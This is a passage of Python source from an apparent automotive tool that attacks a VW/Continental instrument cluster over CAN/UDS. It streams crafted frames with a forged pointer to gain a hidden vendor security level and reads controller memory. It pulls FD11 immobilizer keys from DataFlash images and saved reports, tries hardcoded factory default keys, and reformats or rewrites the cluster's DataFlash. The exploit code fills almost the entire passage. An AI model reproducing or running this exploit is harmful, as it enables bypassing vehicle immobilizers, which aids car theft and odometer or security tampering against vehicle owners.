                        s4f = link.request_uds(b"\x27\x03", 0x67, timeout=1.2, allow_pending=False)
                        if len(s4f) == 6:
                            sv4f = int.from_bytes(s4f[2:6], "big")
                            if sv4f != 0:
                                kv4f = ((sv4f + 0xB80B) & 0xFFFFFFFF).to_bytes(4, "big")
                                link.request_uds(b"\x27\x04" + kv4f, 0x67, timeout=1.5, max_pending=2.0)
                        link.request_uds(bytes.fromhex("2e051401"), 0x6E, timeout=2.0, max_pending=2.5)
                        r4f = link.request_uds(b"\x22\x05\x14", 0x62, timeout=0.6, allow_pending=False)
                        activated_in_4f = len(r4f) >= 4 and r4f[3] == 0x01
                    if activated_in_4f:
                        armed = _send_ec_arm_and_wait()
                    break
        if not armed:
            link._ec_arm_silent = True
            raise RuntimeError(
                tr("can.fpke.ec_arming_readiness_0x1bfca2ee_14_02_was")
            )
        link._ec_arm_silent = False
        reporter.can_log(
            tr(
                "can.fpke.ec_arming_confirmed_0x1bfca2ee_14_02_profile",
                prof_name=prof_name.upper(),
                total_burst_frames=total_burst_frames,
            )
        )

        tpl_sha = str(prof["template_sha256"])
        if tpl_sha not in tried_template_shas:
            tried_template_shas.add(tpl_sha)
            tried_template_profiles.append(prof_name)
        stream_prof_name = prof_name
        last_sent_tpl_prof = stream_prof_name
        poll_rx_pre = getattr(raw_bus_obj, "_slcan_poll_rx", None)
        if not is_test_bus and callable(poll_rx_pre):
            poll_rx_pre()
        bel_before = int(getattr(raw_bus_obj, "_slcan_bel_count", 0) or 0)
        link.stop_keepalive()
        try:
            t_start = time.monotonic()
            if link.gateway_burst is not None:
                link.gateway_burst(frames)  # the J533 bridge sends them itself: a VAS 6154 cannot keep this pace
            else:
                next_frame = time.perf_counter()
                n_frames = len(frames)
                gap_floor_ratio = 1.0 if strict_post_write_gap else 0.80
                for idx, (arb_id, frame_bytes) in enumerate(frames):
                    link.send_frame(arb_id, frame_bytes, extended=True)
                    if eff_delay > 0 and idx + 1 < n_frames:
                        # Enforce a wider minimum gap around the final 4 alternating-ID channel frames
                        # (7.5 ms on serial slcan/canhacker so 0x17FA0E14 cannot overtake 0x1BFCA2ED in bxCAN
                        # and STmin = 5 ms on 0x17F8140E is respected; 1.2 ms on native CAN controllers).
                        step_delay = max(eff_delay, tail_min_delay) if idx >= n_frames - 4 else eff_delay
                        now = time.perf_counter()
                        next_frame += step_delay
                        min_target = now + (step_delay * gap_floor_ratio if not is_test_bus else 0.0)
                        if next_frame < min_target:
                            next_frame = min_target
                        delay = next_frame - now
                        if delay > 0:
                            if is_test_bus:
                                time.sleep(delay)
                            else:
                                if delay > 0.0045:
                                    time.sleep(delay - 0.0020)
                                while time.perf_counter() < next_frame:
                                    pass
            stream_elapsed = round(time.monotonic() - t_start, 3)
        except BaseException:
            link.start_keepalive()
            raise

        if post_exploit_sleep > 0:
            poll_rx_fn = getattr(raw_bus_obj, "_slcan_poll_rx", None)
            if not is_test_bus and callable(poll_rx_fn):
                end_post_sleep = time.monotonic() + post_exploit_sleep
                while time.monotonic() < end_post_sleep:
                    poll_rx_fn()
                    rem_post = end_post_sleep - time.monotonic()
                    if rem_post > 0:
                        time.sleep(min(0.025, rem_post))
                poll_rx_fn()
            else:
                time.sleep(post_exploit_sleep)
        bel_dropped = max(0, int(getattr(raw_bus_obj, "_slcan_bel_count", 0) or 0) - bel_before)
        post_err_raw: bytes | None = None
        while True:
            try:
                post_msg = link.receive_frame(FPKE_ARM_RESPONSE_ID, extended=True, timeout=0.02)
            except TimeoutError:
                break
            post_raw = bytes(post_msg.data)
            if post_raw[:2] in (b"\x14\xed", b"\x14\xee", b"\x14\xef"):
                post_err_raw = post_raw
        link.start_keepalive()

        try:
            if prof_name == primary_tpl_prof and prof_name != initial_prof_name:
                link.sw_profile = initial_prof_name
                link._stack_profile_verified = False
                link._resolved_saved_return = None
                prof = _resolve_link_profile(link)
                prof_name = str(prof["name"])
            cflash_control = fpke_verify_level8_control(link)
            break
        except Exception as exc:
            with contextlib.suppress(Exception):
                link.send_frame(FPKE_ARM_ID, bytes.fromhex("0600000000000000"), extended=True)
            is_nrc33 = isinstance(exc, UdsNegativeResponse) and exc.sid == 0x23 and exc.nrc == 0x33
            if stream_attempt + 1 < len(attempt_specs) and (is_nrc33 or post_err_raw is not None or bel_dropped > 0):
                if prof_name != stream_prof_name:
                    link.sw_profile = stream_prof_name
                    link._stack_profile_verified = False
                    link._resolved_saved_return = None
                    prof = _resolve_link_profile(link)
                    prof_name = str(prof["name"])
                time.sleep(0.08)
                continue
            if prof_name != initial_prof_name:
                link.sw_profile = initial_prof_name
                link._stack_profile_verified = False
                link._resolved_saved_return = None
                prof_name = initial_prof_name
            reset_cleanup_ok = False
            for rst_cmd in (b"\x11\x01", b"\x11\x03"):
                try:
                    link.request_uds(rst_cmd, 0x51, timeout=0.6)
                    reset_cleanup_ok = True
                except Exception:
                    continue
            if not reset_cleanup_ok:
                with contextlib.suppress(Exception):
                    link.request_uds(b"\x11\x02", 0x51, timeout=0.6)
            pn_lbl = getattr(link, "_last_ident_pn", "") or "17"
            sw_lbl = getattr(link, "_last_ident_sw", "") or ""
            unit = (tr("common.part_with_version", pn=pn_lbl, sw=sw_lbl) if sw_lbl else pn_lbl)
            post_exc: BaseException
            if is_nrc33 and not sup.get("verified", True):
                post_exc = RuntimeError(
                    tr(
                        "can.fpke.unverified_sw_level8_refused",
                        unit=unit,
                        prof_name=prof_name.upper(),
                    )
                )
                post_exc._level8_stream_attempted = True  # type: ignore[attr-defined]
                post_exc._tried_template_shas = set(tried_template_shas)  # type: ignore[attr-defined]
                post_exc._tried_template_profiles = list(tried_template_profiles)  # type: ignore[attr-defined]
                raise post_exc from exc
            if post_err_raw is not None:
                code_hex = post_err_raw[:2].hex(" ").upper()
                post_exc = RuntimeError(
                    tr(
                        "can.fpke.instrument_cluster_unit_rejected_frame_stream",
                        unit=unit,
                        code_hex=code_hex,
                        post_raw=post_err_raw.hex(" ").upper(),
                    )
                )
                post_exc._level8_stream_attempted = True  # type: ignore[attr-defined]
                post_exc._tried_template_shas = set(tried_template_shas)  # type: ignore[attr-defined]
                post_exc._tried_template_profiles = list(tried_template_profiles)  # type: ignore[attr-defined]
                raise post_exc from exc
            if is_nrc33:
                post_exc = RuntimeError(
                    tr(
                        "can.fpke.memory_read_0x23_was_refused_cluster_unit",
                        unit=unit,
                        prof_name=prof_name.upper(),
                    )
                )
                post_exc._level8_stream_attempted = True  # type: ignore[attr-defined]
                post_exc._tried_template_shas = set(tried_template_shas)  # type: ignore[attr-defined]
                post_exc._tried_template_profiles = list(tried_template_profiles)  # type: ignore[attr-defined]
                raise post_exc from exc
            exc._level8_stream_attempted = True  # type: ignore[attr-defined]
            exc._tried_template_shas = set(tried_template_shas)  # type: ignore[attr-defined]
            exc._tried_template_profiles = list(tried_template_profiles)  # type: ignore[attr-defined]
            raise
    prof = _resolve_link_profile(link)
    reporter.can_log(
        tr(
            "can.fpke.vendor_level_8_established_stream_elapsed_s",
            stream_elapsed=f'{stream_elapsed:.3f}',
            cflash_control=cflash_control[:4].hex(' ').upper(),
        )
    )
    reporter.info(tr("can.fpke.can_read_session_established"))
    return {
        "sw_profile": prof["name"],
        "block_buffer": f"0x{prof['block_buffer']:08X}",
        "cantp_channel": prof["cantp_channel"],
        "cantp_pointer": f"0x{prof['cantp_ptr']:08X}",
        "pointer_frame": prof["pointer_frame"],
        "forged_pointer": f"0x{prof['forged_ptr']:08X}",
        "level_address": f"0x{prof['level_address']:08X}",
        "vendor_level": FPKE_REQUIRED_LEVEL,
        "template_sha256": prof["template_sha256"],
        "stream_elapsed_s": stream_elapsed,
        "cflash_first_16": cflash_control.hex(),
    }


def _fpke_auth_fd11_level(
    link: FpkeCanLink,
    key_16b: bytes,
    *,
    level: int = 6,
    challenge: bytes | None = None,
) -> str:
    """Authenticate `FD11` diagnostic level (`6` or `7`) in `10 60` using `key_16b`."""
    if len(key_16b) != 16:
        raise ValueError("FD11 key must contain exactly 16 bytes")
    if level not in (6, 7):
        raise ValueError(f"Unsupported FD11 level: {level}")
    t16 = bytes(range(16))
    t8 = bytes(range(0x10, 0x18))
    ch = challenge
    if ch is None:
        with contextlib.suppress(Exception):
            link.request_uds(b"\x10\x03", 0x50, timeout=1.5)
        link.request_uds(b"\x10\x60", 0x50, timeout=3.0)
        req03 = b"\x2e\xfd\x11\x03" + t16 + t8 + bytes([level])
        try:
            ch = link.request_uds(req03, 0x6E, timeout=3.0)
        except UdsNegativeResponse as exc:
            if exc.sid != 0x2E or exc.nrc not in (0x22, 0x24, 0x33):
                raise
            with contextlib.suppress(Exception):
                link.request_uds(b"\x2e\xfd\x11\x04" + bytes(32), 0x6E, timeout=1.5)
            with contextlib.suppress(Exception):
                link.request_uds(b"\x10\x01", 0x50, timeout=1.0)
                link.request_uds(b"\x10\x03", 0x50, timeout=1.5)
                link.request_uds(b"\x10\x60", 0x50, timeout=2.5)
            ch = link.request_uds(req03, 0x6E, timeout=3.0)
    if len(ch) != 26 or ch[:3] != b"\x6e\xfd\x11":
        raise RuntimeError(f"Unexpected FD11 challenge response: {ch.hex()}")
    identifier = ch[11:26].hex()
    proof = build_fd11_proof(ch, key_16b, t16=t16, t8=t8)
    is_test_bus = str(getattr(getattr(getattr(link, "bus", None), "__class__", None), "__module__", "") or "").startswith(
        "test"
    )
    try:
        resp04 = link.request_uds(
            b"\x2e\xfd\x11\x04" + proof,
            0x6E,
            timeout=6.0,
            allow_pending=True,
            max_pending=None if is_test_bus else 28.0,
        )
    except (TimeoutError, UdsNegativeResponse) as exc04:
        if not _is_uds_pending_hang(exc04):
            raise
        _wait_fpke_dcm_idle(link, max_wait=0.2 if is_test_bus else 28.0)
        resp01_chk = link.request_uds(b"\x2e\xfd\x11\x01", 0x6E, timeout=2.0)
        if len(resp01_chk) >= 4 and resp01_chk[:3] == b"\x6e\xfd\x11" and resp01_chk[3] == level:
            return identifier
        raise
    if resp04 != b"\x6e\xfd\x11":
        raise RuntimeError(f"FD11 04 rejected: {resp04.hex()}")
    if level == 6:
        with contextlib.suppress(UdsNegativeResponse):
            resp06 = link.request_uds(b"\x2e\xfd\x11\x06", 0x6E, timeout=3.0)
            if len(resp06) == 39 and resp06[:3] == b"\x6e\xfd\x11":
                crc_calc = struct.pack("<I", zlib.crc32(resp06[3:-4]) & 0xFFFFFFFF)
                if crc_calc != resp06[-4:]:
                    raise RuntimeError("FD11 06 response CRC-32 mismatch")
    else:
        with contextlib.suppress(UdsNegativeResponse):
            resp01 = link.request_uds(b"\x2e\xfd\x11\x01", 0x6E, timeout=2.0)
            if len(resp01) >= 4 and resp01[:3] == b"\x6e\xfd\x11" and resp01[3] != level:
                raise RuntimeError(f"FD11 level verification mismatch: {resp01.hex()}")
    return identifier


def _extract_fpke_fd11_keys(
    dflash_bytes: bytes | None,
    cflash_bytes: bytes | dict[str, Any] | None = None,
) -> dict[str, Any]:
    """Extract `(fd11_id, l7_key, l6_key)` and EEL pool health from a 64 KiB FPK_E DataFlash image."""
    out: dict[str, Any] = {
        "fd11_id": "",
        "l7": None,
        "l6": None,
        "pool_healthy": False,
        "active_ids": 0,
        "inconsistent": 0,
    }
    if not dflash_bytes or len(dflash_bytes) != FPKE_DFLASH_SIZE:
        return out
    with contextlib.suppress(Exception):
        cf_opt: Any = cflash_bytes if isinstance(cflash_bytes, (bytes, dict)) else None
        clean_df, _ = normalize_fpke_dflash_for_faci(dflash_bytes, cf_opt)
        info = analyze_fpke_dflash(clean_df, cf_opt)
        pool = info.get("pool") or {}
        states = pool.get("states") or {}
        active_ids = int(pool.get("active_ids") or 0)
        inconsistent = int(states.get("inconsistent") or 0)
        has_68 = bool((info.get("immo_config") or {}).get("EEL_0x68_present"))
        out["active_ids"] = active_ids
        out["inconsistent"] = inconsistent
        out["pool_healthy"] = inconsistent == 0 and active_ids >= 8 and has_68

        def _populate_keys(src_info: dict[str, Any]) -> None:
            raw_fid = str(src_info.get("fd11_identifier") or "").strip().lower()
            if not out["fd11_id"] and raw_fid not in ("", "ff" * 15, "00" * 15):
                out["fd11_id"] = raw_fid
            for item in src_info.get("items", []):
                if not isinstance(item, dict):
                    continue
                kid = item.get("key_id")
                raw_hex = "".join(str(item.get("hex") or "").split())
                if len(raw_hex) != 32:
                    continue
                raw_k = bytes.fromhex(raw_hex)
                if raw_k in (b"\x00" * 16, b"\xff" * 16):
                    continue
                if kid == "fd11_l7" and item.get("crc_valid", True) and out["l7"] is None:
                    out["l7"] = raw_k
                elif kid == "fd11_l0_6" and item.get("crc_valid", True) and out["l6"] is None:
                    out["l6"] = raw_k

        _populate_keys(info)
        if not out["fd11_id"] or out["l7"] is None:
            _populate_keys(analyze_fpke_dflash(dflash_bytes, cf_opt))
    return out


def _find_saved_fpke_fd11_keys(link: FpkeCanLink) -> list[tuple[str, int, bytes]]:
    """Collect recent `(fd11_id_hex, level, key_16b)` entries from saved `fpke_report.json` / `fpke_write_report.json` sessions."""
    bus_mod = str(getattr(getattr(getattr(link, "bus", None), "__class__", None), "__module__", "") or "")
    link_mod = str(getattr(getattr(link, "__class__", None), "__module__", "") or "")
    if bus_mod.startswith("test") or link_mod.startswith("test"):
        return []
    roots: list[Path] = []
    seen_roots: set[Path] = set()
    try:
        from contitool.storage import runs_root

        cand_roots = [
            runs_root(),
            Path.home() / "Documents" / "ContiTool" / "contitool_runs",
            Path.cwd() / "contitool_runs",
        ]
    except Exception:
        cand_roots = [Path.home() / "Documents" / "ContiTool" / "contitool_runs", Path.cwd() / "contitool_runs"]
    for root in cand_roots:
        with contextlib.suppress(OSError):
            if root.is_dir():
                res = root.resolve()
                if res not in seen_roots:
                    seen_roots.add(res)
                    roots.append(res)
    report_files: list[Path] = []
    for root in roots:
        for pat in ("**/fpke_report.json", "**/fpke_write_report.json"):
            with contextlib.suppress(OSError):
                report_files.extend(root.glob(pat))
    report_files.sort(key=lambda p: p.stat().st_mtime if p.exists() else 0.0, reverse=True)

    found: list[tuple[str, int, bytes]] = []
    seen_keys: set[tuple[int, bytes]] = set()
    for rep_path in report_files[:48]:
        with contextlib.suppress(Exception):
            doc = json.loads(rep_path.read_text(encoding="utf-8"))
            sec = doc.get("secrets") if isinstance(doc, dict) else None
            if not isinstance(sec, dict):
                continue
            fid = "".join(str(sec.get("fd11_identifier") or "").split()).lower()
            for item in sec.get("items", []):
                if not isinstance(item, dict) or not item.get("crc_valid", True):
                    continue
                kid = item.get("key_id")
                lvl = 7 if kid == "fd11_l7" else (6 if kid == "fd11_l0_6" else 0)
                raw_hex = "".join(str(item.get("hex") or "").split())
                if not lvl or len(raw_hex) != 32:
                    continue
                k16 = bytes.fromhex(raw_hex)
                if k16 in (b"\x00" * 16, b"\xff" * 16) or (lvl, k16) in seen_keys:
                    continue
                seen_keys.add((lvl, k16))
                found.append((fid, lvl, k16))
    return found


def _fpke_fd11_prepare_eel_restore(
    link: FpkeCanLink,
    *,
    working_key: bytes,
    ident_hex: str,
    fd11_bundle: dict[str, Any],
    is_test_bus: bool,
    reporter: OperationReporter = NULL_REPORTER,
) -> tuple[bool, bytes, str, bool, bool]:
    """Run UDS `2E FDE3` / `2E FD30` (`R_EEL_CMD_FORMAT`) under `FD11` Level 7 before full DataFlash backup restore."""
    from contitool.core.kombi import KOMBI_VIRGIN_ROM_FD11_ID, KOMBI_VIRGIN_ROM_SL7_KEY

    if not bool(fd11_bundle.get("pool_healthy", False)):
        raise RuntimeError(
            tr(
                "can.fpke.recovery_requires_healthy_dflash_backup",
                active_ids=int(fd11_bundle.get("active_ids") or 0),
                inconsistent=int(fd11_bundle.get("inconsistent") or 0),
            )
        )

    cand_fid = str(fd11_bundle.get("fd11_id") or "").strip().lower()
    cand_l7 = fd11_bundle.get("l7")
    allow_foreign = bool(fd11_bundle.get("allow_foreign"))
    link._fpke_fd11_recovery = (7, working_key)
    link._fpke_fd11_bundle = dict(fd11_bundle)

    t16 = bytes(range(16))
    t8 = bytes(range(0x10, 0x18))
    cur_key = working_key
    cur_ident = ident_hex
    cycling_detected = False

    def _reauth_sl7() -> bool:
        nonlocal cur_key, cur_ident
        reset_done = False
        for _att in range(3):
            if cycling_detected:
                _sync_boot_boundary(max_wait=1.75)
            with link.paused_keepalive():
                if not cycling_detected:
                    with contextlib.suppress(Exception):
                        resp01_cur = link.request_uds(b"\x2e\xfd\x11\x01", 0x6E, timeout=1.2)
                        if len(resp01_cur) >= 4 and resp01_cur[:3] == b"\x6e\xfd\x11" and resp01_cur[3] >= 7:
                            return True
                try:
                    if not cycling_detected:
                        with contextlib.suppress(Exception):
                            link.request_uds(b"\x10\x03", 0x50, timeout=1.5)
                    link.request_uds(b"\x10\x60", 0x50, timeout=1.2 if cycling_detected else 2.5)
                    req03 = b"\x2e\xfd\x11\x03" + t16 + t8 + b"\x07"
                    try:
                        ch_now = link.request_uds(req03, 0x6E, timeout=1.2 if cycling_detected else 2.5)
                    except UdsNegativeResponse as exc_c:
                        if exc_c.sid == 0x2E and exc_c.nrc in (0x21, 0x22, 0x24, 0x33):
                            with contextlib.suppress(Exception):
                                link.request_uds(b"\x2e\xfd\x11\x04" + bytes(32), 0x6E, timeout=1.2)
                                link.request_uds(b"\x10\x01", 0x50, timeout=0.8)
                                link.request_uds(b"\x10\x03", 0x50, timeout=1.5)
                                link.request_uds(b"\x10\x60", 0x50, timeout=2.5)
                            ch_now = link.request_uds(req03, 0x6E, timeout=2.5)
                        else:
                            continue
                except Exception as exc_ra:
                    reporter.can_log(f"FD11 SL7 re-auth attempt #{_att + 1}/3 failed: {exc_ra}")
                    time.sleep(0.02 if is_test_bus else 0.15)
                    continue
            if len(ch_now) != 26 or ch_now[:3] != b"\x6e\xfd\x11":
                continue
            if bytes(ch_now[3:11]) in (b"\xff" * 8, b"\x00" * 8):
                if not reset_done:
                    reset_done = True
                    with contextlib.suppress(Exception):
                        link.request_uds(b"\x11\x02", 0x51, timeout=2.5)
                    _wait_reboot_and_wake()
                continue
            id_now = bytes(ch_now[11:26])
            keys_try: list[bytes] = []

            def _push(k_opt: Any) -> None:
                if isinstance(k_opt, bytes) and len(k_opt) == 16 and k_opt not in keys_try:
                    keys_try.append(k_opt)

            if id_now == FPKE_VIRGIN_ROM_FD11_ID:
                _push(FPKE_VIRGIN_ROM_SL7_KEY)
            elif id_now == KOMBI_VIRGIN_ROM_FD11_ID:
                _push(KOMBI_VIRGIN_ROM_SL7_KEY)
            elif id_now == b"\xff" * 15:
                _push(b"\xff" * 16)
            elif id_now == b"\x00" * 15:
                _push(b"\x00" * 16)
            if cand_fid and id_now.hex().lower() == cand_fid:
                _push(cand_l7)
            _push(cur_key)
            _push(FPKE_VIRGIN_ROM_SL7_KEY)
            _push(cand_l7)
            _push(b"\xff" * 16)
            _push(KOMBI_VIRGIN_ROM_SL7_KEY)
            with link.paused_keepalive():
                for i_k, k_cand in enumerate(keys_try[:2]):
                    try:
                        cur_ident = _fpke_auth_fd11_level(link, k_cand, level=7, challenge=ch_now if i_k == 0 else None)
                        cur_key = k_cand
                        link._fpke_fd11_recovery = (7, cur_key)
                        return True
                    except Exception:
                        continue
        return False

    def _wait_reboot_and_wake() -> None:
        link._stack_profile_verified = False
        link._resolved_saved_return = None
        wait_end = time.monotonic() + (0.05 if is_test_bus else 4.2)
        while time.monotonic() < wait_end:
            with contextlib.suppress(Exception):
                link.bus.recv(timeout=min(0.05, max(0.005, wait_end - time.monotonic())))
        wake_deadline = time.monotonic() + (0.2 if is_test_bus else 4.5)
        while time.monotonic() < wake_deadline:
            try:
                link.request_uds(b"\x10\x03", 0x50, timeout=0.8, allow_pending=False)
                break
            except Exception:
                time.sleep(0.02 if is_test_bus else 0.25)

    def _sync_boot_boundary(max_wait: float = 1.75) -> bool:
        if is_test_bus or link._needs_hw_uds():
            return False
        deadline = time.monotonic() + max_wait
        while time.monotonic() < deadline:
            rem = max(0.005, min(0.05, deadline - time.monotonic()))
            msg = None
            with contextlib.suppress(Exception):
                msg = link.bus.recv(timeout=rem)
            if msg is None:
                continue
            arb = int(getattr(msg, "arbitration_id", -1))
            is_ext = bool(getattr(msg, "is_extended_id", False))
            raw = bytes(getattr(msg, "data", b"") or b"")
            link.rx_frames += 1
            link._record_frame("rx", arb, is_ext, raw)
            if is_ext and arb == 0x1B000014 and len(raw) >= 4 and raw[0] == 0x14 and (raw[2] & 0x40) == 0:
                return True
        return False

    def _probe_ram_write() -> bool:
        if not _reauth_sl7():
            return False
        try:
            prof_now = _refine_link_profile_from_stack(link, force=True)
            p_addr = int(prof_now["source_param"])
            orig_4 = fpke_read_memory_0x23(link, p_addr, 4, timeout=1.5)
            link.request_uds(
                b"\x3d\x44" + p_addr.to_bytes(4, "big") + b"\x00\x00\x00\x04" + orig_4,
                0x7D,
                timeout=1.5,
            )
            return True
        except Exception as exc_p:
            reporter.can_log(f"FD11 SL7 UDS 0x3D probe after DID step: {exc_p}")
            return False

    def _log_recovery_state_snapshot(eel_ram_opt: int | None = None) -> None:
        if is_test_bus or not _reauth_sl7():
            return
        eel_st_addr = (eel_ram_opt + 0x13C) if eel_ram_opt is not None else 0xFEDF63B4
        eel_p7_addr = (eel_ram_opt + 0x58) if eel_ram_opt is not None else 0xFEDF62D0
        snap_parts: list[str] = []
        for label_s, addr_s, len_s in (
            ("fee", 0xFEDE14C0, 20),
            ("fee_st", 0xFEDF330C, 8),
            ("eel", eel_st_addr, 28),
            ("eel_p7", eel_p7_addr, 4),
            ("wdm", 0xFEDE1592, 26),
            ("rram_rst", 0x3FCE4030, 28),
            ("rram_exea", 0x3FCE4408, 12),
        ):
            with contextlib.suppress(Exception):
                raw_s = fpke_read_memory_0x23(link, addr_s, len_s, timeout=1.0)
                snap_parts.append(f"{label_s}={raw_s.hex()}")
        if snap_parts:
            reporter.can_log("FD11 SL7 state snapshot: " + " ".join(snap_parts))

    link.start_keepalive()
    did_prepare_cmd = struct.pack(">BH", 0x2E, 0xFDE3)
    did_format_no_reset_cmd = struct.pack(">BHB", 0x2E, 0xFD30, 0x42)
    did_format_reset_cmd = struct.pack(">BHB", 0x2E, 0xFD30, 0x00)
    did_reset_cmd = struct.pack(">BB", 0x11, 0x02)

    boot_synced_init = _sync_boot_boundary(max_wait=1.75)
    if boot_synced_init:
        cycling_detected = True

    fee_meta: dict[str, int | None] = {"ev_fee_timeout": None, "ev_fee_main": None, "eel_ram_base": None}
    if not is_test_bus or bool(getattr(link.bus, "_has_cflash_fee_text", False)):
        if cycling_detected:
            _reauth_sl7()
        fee_meta = _probe_live_cflash_fee_events(link, reauth_fn=_reauth_sl7, reporter=reporter)
    ev_fee_timeout = fee_meta.get("ev_fee_timeout")
    ev_fee_main = fee_meta.get("ev_fee_main")
    eel_ram_base = fee_meta.get("eel_ram_base")

    def _read_eel_runtime_state() -> tuple[int | None, int | None, int | None]:
        if eel_ram_base is None:
            return None, None, None
        with contextlib.suppress(Exception):
            raw_eel = fpke_read_memory_0x23(link, eel_ram_base + 0x13C, 28, timeout=0.8)
            n_prep, n_inv, _free_sp, op_st = struct.unpack_from("<HHIB", raw_eel, 0x10)
            return int(n_prep), int(n_inv), int(op_st)
        return None, None, None

    def _pulse_fee_events(*, include_main: bool = True) -> bool:
        if ev_fee_timeout is None:
            return False
        try:
            link.request_uds(struct.pack(">BHH", 0x2E, 0xFDF7, ev_fee_timeout), 0x6E, timeout=0.45, allow_pending=False)
        except Exception:
            return False
        if include_main and ev_fee_main is not None:
            with contextlib.suppress(Exception):
                link.request_uds(struct.pack(">BHH", 0x2E, 0xFDF7, ev_fee_main), 0x6E, timeout=0.45, allow_pending=False)
        return True

    def _freeze_eed_and_fee() -> None:
        with contextlib.suppress(Exception):
            link.request_uds(b"\x2e\xfd\x0e\x01", 0x6E, timeout=0.6, allow_pending=False)
        with contextlib.suppress(Exception):
            link.request_uds(b"\x2e\xfd\x31\x01", 0x6E, timeout=0.8, allow_pending=False)

    def _stabilize_fee_queue(*, min_duration_s: float = 1.6, max_duration_s: float = 3.5) -> tuple[bool, int | None, int | None]:
        if ev_fee_timeout is None:
            return False, None, None
        _freeze_eed_and_fee()
        t_start_st = time.monotonic()
        last_poll = 0.0
        n_prep_cur: int | None = None
        op_st_cur: int | None = None
        stayed_alive = True
        pulse_count = 0
        while True:
            reporter.check_cancelled()
            if not _pulse_fee_events(include_main=True):
                stayed_alive = False
                break
            pulse_count += 1
            now_st = time.monotonic()
            elapsed = now_st - t_start_st
            if eel_ram_base is not None and (now_st - last_poll >= 0.25 or elapsed >= max_duration_s):
                last_poll = now_st
                n_prep_cur, _n_inv_cur, op_st_cur = _read_eel_runtime_state()
                if op_st_cur is not None and op_st_cur <= 1 and elapsed >= (0.05 if is_test_bus else 0.40):
                    break
            if elapsed >= max_duration_s:
                break
            if elapsed >= min_duration_s and n_prep_cur is not None and n_prep_cur >= 2:
                break
            time.sleep(0.005 if is_test_bus else 0.025)
        reporter.can_log(
            f"FD11 SL7 FEE stabilize done ({time.monotonic() - t_start_st:.2f}s, alive={stayed_alive}, "
            f"pulses={pulse_count}, ev_to=0x{ev_fee_timeout:04X}, "
            f"ev_main={f'0x{ev_fee_main:04X}' if ev_fee_main is not None else 'none'}, "
            f"n_prep={n_prep_cur}, op_status={op_st_cur})"
        )
        return stayed_alive and pulse_count > 0, n_prep_cur, op_st_cur

    if boot_synced_init:
        if _reauth_sl7() and ev_fee_timeout is not None:
            st_ok, _, _ = _stabilize_fee_queue(
                min_duration_s=0.10 if is_test_bus else 1.7,
                max_duration_s=0.25 if is_test_bus else 3.5,
            )
            if not st_ok and _sync_boot_boundary(max_wait=1.75) and _reauth_sl7():
                _stabilize_fee_queue(
                    min_duration_s=0.10 if is_test_bus else 1.7,
                    max_duration_s=0.25 if is_test_bus else 3.5,
                )

    if getattr(link, "_pre_recovery_dflash_raw", None) is None:
        if cycling_detected and ev_fee_timeout is not None:
            pre_buf = bytearray()
            raw_bus_pre = getattr(getattr(link, "bus", None), "_bus", None) or getattr(link, "bus", None)
            pre_chunk = 256 if getattr(raw_bus_pre, "serialPortOrig", None) is not None else 500
            for slice_off in range(0, FPKE_DFLASH_SIZE, 8192):
                reporter.check_cancelled()
                if not _pulse_fee_events(include_main=False):
                    if _reauth_sl7():
                        _freeze_eed_and_fee()
                        _pulse_fee_events(include_main=False)
                part_raw, _ = fpke_read_region_in_session(
                    link,
                    mode="direct",
                    source=FPKE_DFLASH_ADDR + slice_off,
                    length=min(8192, FPKE_DFLASH_SIZE - slice_off),
                    chunk_size=pre_chunk,
                    use_stream=False,
                    label="DataFlash (pre-recovery)",
                    reporter=reporter,
                )
                pre_buf.extend(part_raw)
            pre_raw = bytes(pre_buf)
        else:
            pre_raw, _ = _read_verified_dflash(
                link,
                use_stream=False,
                attempts=1,
                label="DataFlash (pre-recovery)",
                reporter=reporter,
            )
        eff_cf_pre = _probe_live_cflash_eel_layout(link)
        pre_clean, _ = normalize_fpke_dflash_for_faci(pre_raw, eff_cf_pre)
        link._pre_recovery_dflash_raw = pre_clean
        pre_info = analyze_fpke_dflash(pre_clean, eff_cf_pre)
        pre_fd11 = str(pre_info.get("fd11_identifier") or "").strip().lower()
        if pre_fd11 and pre_fd11 not in ("ff" * 15, "00" * 15) and (not cand_fid or pre_fd11 != cand_fid) and not allow_foreign:
            raise RuntimeError(
                tr(
                    "can.fpke.refusing_write_foreign_cluster_dataflash_dump",
                    cand_fd11=(cand_fid.upper() or tr("can.fpke.missing")),
                    live_fd11=pre_fd11.upper(),
                )
            )

    for _prep_att in range(3):
        boot_synced = (
            _sync_boot_boundary(max_wait=1.75)
            if (cycling_detected and ev_fee_timeout is None)
            else False
        )
        if boot_synced:
            cycling_detected = True
        if not _reauth_sl7():
            continue
        if cycling_detected and ev_fee_timeout is not None:
            if not _pulse_fee_events(include_main=True):
                if _reauth_sl7():
                    _freeze_eed_and_fee()
                    _pulse_fee_events(include_main=True)
        prep_to = 1.35 if (cycling_detected and ev_fee_timeout is None) else 3.5
        reporter.can_log(
            f"FD11 SL7 running FDE3 state-prepare (attempt #{_prep_att + 1}/3, boot_synced={boot_synced or boot_synced_init})"
        )
        stop_prep_retries = False
        try:
            link.request_uds(did_prepare_cmd, 0x6E, timeout=prep_to, allow_pending=True, max_pending=prep_to)
        except UdsNegativeResponse as exc_prep_nrc:
            reporter.can_log(f"FD11 SL7 FDE3 attempt #{_prep_att + 1}/3: {exc_prep_nrc}")
            if exc_prep_nrc.nrc in (0x31, 0x72):
                stop_prep_retries = True
        except Exception as exc_prep:
            reporter.can_log(f"FD11 SL7 FDE3 attempt #{_prep_att + 1}/3: {exc_prep}")
        if cycling_detected and ev_fee_timeout is None:
            _sync_boot_boundary(max_wait=1.75)
        if _probe_ram_write():
            return True, cur_key, cur_ident, True, False
        if stop_prep_retries or (cycling_detected and ev_fee_timeout is not None):
            break

    _log_recovery_state_snapshot(eel_ram_base)

    formatted = False
    for _fmt_att in range(2):
        if cycling_detected and (_fmt_att > 0 or ev_fee_timeout is None):
            if _sync_boot_boundary(max_wait=1.75):
                cycling_detected = True
        if not _reauth_sl7():
            continue
        if ev_fee_timeout is not None:
            st_ok, _, _ = _stabilize_fee_queue(
                min_duration_s=0.10 if is_test_bus else (1.7 if cycling_detected else 0.8),
                max_duration_s=0.25 if is_test_bus else 3.5,
            )
            if not st_ok:
                if _sync_boot_boundary(max_wait=1.75):
                    cycling_detected = True
                if not _reauth_sl7():
                    continue
                _stabilize_fee_queue(
                    min_duration_s=0.10 if is_test_bus else 1.7,
                    max_duration_s=0.25 if is_test_bus else 3.5,
                )
        if not _reauth_sl7():
            continue
        if _fmt_att == 0:
            reporter.info(tr("can.fpke.fd11_lv7_formatting_corrupted_eel_pool"))

